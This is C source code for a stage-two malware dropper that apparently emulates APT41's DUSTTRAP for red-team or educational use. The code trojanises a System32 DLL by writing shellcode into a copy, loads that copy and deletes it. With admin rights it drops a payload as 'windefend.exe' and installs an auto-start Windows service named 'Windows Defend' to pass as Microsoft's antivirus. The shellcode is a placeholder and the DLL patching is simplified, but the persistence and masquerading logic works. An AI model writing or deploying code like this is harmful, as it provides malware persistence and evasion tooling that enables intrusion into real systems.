// stage2_dropper.c - Stage 2 for DUSTTRAP Emulation
// Educational use only
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <shlobj.h>
#include <sddl.h>

#define PERSISTENCE_ENABLED 1 // Set to 0 to disable service persistence
#define SERVICE_NAME "Windows Defend"
#define SERVICE_EXE "windefend.exe"
#define SHELLCODE_FILENAME "shellcode.bin"
// Use a hardcoded DLL path for trojanization (not on blocklist)
#define TROJANIZED_DLL_PATH "C:\\Windows\\System32\\version.dll.troj"
#define MUTEX_NAME "ICMzUEkdLNayBdWF"

// Blocklist (full, per APT41 TTP)
const char* blocklist[] = {
    "cfgmgr32.dll",
    "combase.dll",
    "cryptbase.dll",
    "cryptsp.dll",
    "dhcpcsvc.dll",
    "dhcpcsvc6.dll",
    "dnsapi.dll",
    "FWPUCLNT.DLL",
    "gdi32.dll",
    "gdi32full.dll",
    "iertutil.dll",
    "imm32.dll",
    "IPHLPAPI.DLL",
    "kernel.appcore.dll",
    "kernel32.dll",
    "KernelBase.dll",
    "locale.nls",
    "msvcp_win.dll",
    "msvcrt.dll",
    "mswsock.dll",
    "NapiNSP.dll",
    "nlaapi.dll",
    "nsi.dll",
    "ntdll.dll",
    "ntmarta.dll",
    "oleaut32.dll",
    "OnDemandConnRouteHelper.dll",
    "pnrpnsp.dll",
    "powrprof.dll",
    "advapi32.dll",
    "apphelp.dll",
    "bcrypt.dll",
    "bcryptprimitives.dll",
    "profapi.dll",
    "rasadhlp.dll",
    "rpcrt4.dll",
    "rsaenh.dll",
    "sechost.dll",
    "SHCore.dll",
    "shell32.dll",
    "shlwapi.dll",
    "sspicli.dll",
    "ucrtbase.dll",
    "urlmon.dll",
    "user32.dll",
    "userenv.dll",
    "webio.dll",
    "win32u.dll",
    "windows.storage.dll",
    "winhttp.dll",
    "wininet.dll",
    "winnlsres.dll",
    "winnsi.dll",
    "winrnr.dll",
    "winsta.dll",
    "ws2_32.dll",
    "wshbth.dll",
    "Wtsapi32.dll",
    NULL
};

// Demo shellcode (MessageBoxA)
unsigned char shellcode[] = {
    0x90, 0x90, 0x90, 0xC3 // NOP NOP NOP RET (replace with real shellcode)
};
unsigned int shellcode_len = 4;

// Helper: Check if running as admin
BOOL is_admin() {
    BOOL isAdmin = FALSE;
    PSID adminGroup = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    if (AllocateAndInitializeSid(&ntAuth, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0, &adminGroup)) {
        CheckTokenMembership(NULL, adminGroup, &isAdmin);
        FreeSid(adminGroup);
    }
    return isAdmin;
}

// Helper: Find a non-blocklisted DLL in System32
int find_target_dll(char* out_path, size_t out_sz) {
    const char* candidates[] = { "version.dll", "winmm.dll", "wsock32.dll", NULL };
    char sysdir[MAX_PATH];
    GetSystemDirectoryA(sysdir, MAX_PATH);
    for (int i = 0; candidates[i]; ++i) {
        int block = 0;
        for (int j = 0; blocklist[j]; ++j) {
            if (_stricmp(candidates[i], blocklist[j]) == 0) { block = 1; break; }
        }
        if (block) continue;
        snprintf(out_path, out_sz, "%s\\%s", sysdir, candidates[i]);
        FILE* f = fopen(out_path, "rb");
        if (f) { fclose(f); return 1; }
    }
    return 0;
}

// Helper: Overwrite .text section with shellcode (simplified, not PE-aware)
int trojanize_dll(const char* dll_path, const unsigned char* shellcode, unsigned int shellcode_len, const char* out_troj, size_t out_sz) {
    FILE* f = fopen(dll_path, "rb");
    if (!f) return 0;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char* buf = (unsigned char*)malloc(sz);
    fread(buf, 1, sz, f);
    fclose(f);
    // Overwrite start of file with shellcode (for demo, not real .text section)
    memcpy(buf, shellcode, shellcode_len < sz ? shellcode_len : sz);
    f = fopen(out_troj, "wb");
    if (!f) { free(buf); return 0; }
    fwrite(buf, 1, sz, f);
    fclose(f);
    free(buf);
    return 1;
}

// Helper: Load trojanized DLL
int load_troj_dll(const char* troj_path) {
    HMODULE h = LoadLibraryA(troj_path);
    return h != NULL;
}

// Helper: Restore original DLL (delete trojanized copy)
void restore_troj_dll(const char* troj_path) {
    DeleteFileA(troj_path);
}

// Helper: Write shellcode to disk as windefend.exe
int write_shellcode_exe(const char* exe_path, const unsigned char* shellcode, unsigned int shellcode_len) {
    FILE* f = fopen(exe_path, "wb");
    if (!f) return 0;
    fwrite(shellcode, 1, shellcode_len, f);
    fclose(f);
    return 1;
}

// Helper: Create Windows service for persistence
int create_service(const char* exe_path) {
    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) return 0;
    SC_HANDLE svc = CreateServiceA(
        scm, SERVICE_NAME, SERVICE_NAME,
        SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START, SERVICE_ERROR_NORMAL,
        exe_path, NULL, NULL, NULL, NULL, NULL);
    if (!svc) { CloseServiceHandle(scm); return 0; }
    StartServiceA(svc, 0, NULL);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return 1;
}

// Entry point (DllMain for reflective load, or main for test)
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    if (ul_reason_for_call != DLL_PROCESS_ATTACH) return TRUE;
    // Trojanize DLL
    char dll_path[MAX_PATH] = "C:\\Windows\\System32\\version.dll"; // Hardcoded, not on blocklist
    if (!find_target_dll(dll_path, sizeof(dll_path))) return TRUE;
    // Use hardcoded trojanized path
    if (!trojanize_dll(dll_path, shellcode, shellcode_len, TROJANIZED_DLL_PATH, sizeof(TROJANIZED_DLL_PATH))) return TRUE;
    load_troj_dll(TROJANIZED_DLL_PATH);
    restore_troj_dll(TROJANIZED_DLL_PATH);
    // Optional persistence
#if PERSISTENCE_ENABLED
    if (is_admin()) {
        char exe_path[MAX_PATH];
        SHGetFolderPathA(NULL, CSIDL_COMMON_APPDATA, NULL, 0, exe_path);
        strcat(exe_path, "\\windefend.exe");
        if (write_shellcode_exe(exe_path, shellcode, shellcode_len)) {
            create_service(exe_path);
        }
    }
#endif
    return TRUE;
}
